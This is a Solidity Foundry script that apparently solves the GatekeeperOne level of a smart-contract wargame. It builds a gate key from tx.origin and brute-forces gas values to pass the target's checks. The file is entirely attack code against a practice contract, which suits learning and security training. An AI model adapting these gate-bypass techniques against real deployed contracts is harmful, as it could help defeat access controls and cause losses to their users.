// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ITarget {
    function enter(bytes8 _gateKey) external returns (bool);
}

contract Attacker {
    function _buildGateKey() internal view returns (bytes8) {

        //  take the lower 16 bits of tx.origin
        uint16 originLower16 = uint16(uint160(tx.origin));
        uint64 upper32 = 1;
        uint64 lower32 = uint64(uint32(originLower16));
        // combine to form the bytes8 key
        uint64 key64 = (upper32 << 32) | lower32;
        return bytes8(key64);
    }

    function attack(address _target, uint256 baseGas) external {
        bytes8 gateKey = _buildGateKey();

        // try different gas values to pass the gate
        for (uint256 i = 0; i < 300; i++) {
            (bool success, ) = _target.call{gas: baseGas + i}(
                abi.encodeWithSignature("enter(bytes8)", gateKey)
            );

            if (success) {
                console2.log("GatekeeperOne passed, gas:", baseGas + i);
                break;
            }
        }
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        Attacker attacker = new Attacker();

        // after few attempts, starting gas around 8191 * 10 works
        attacker.attack(INSTANCE, 8191 * 10);

        tearDownBase();
    }
}
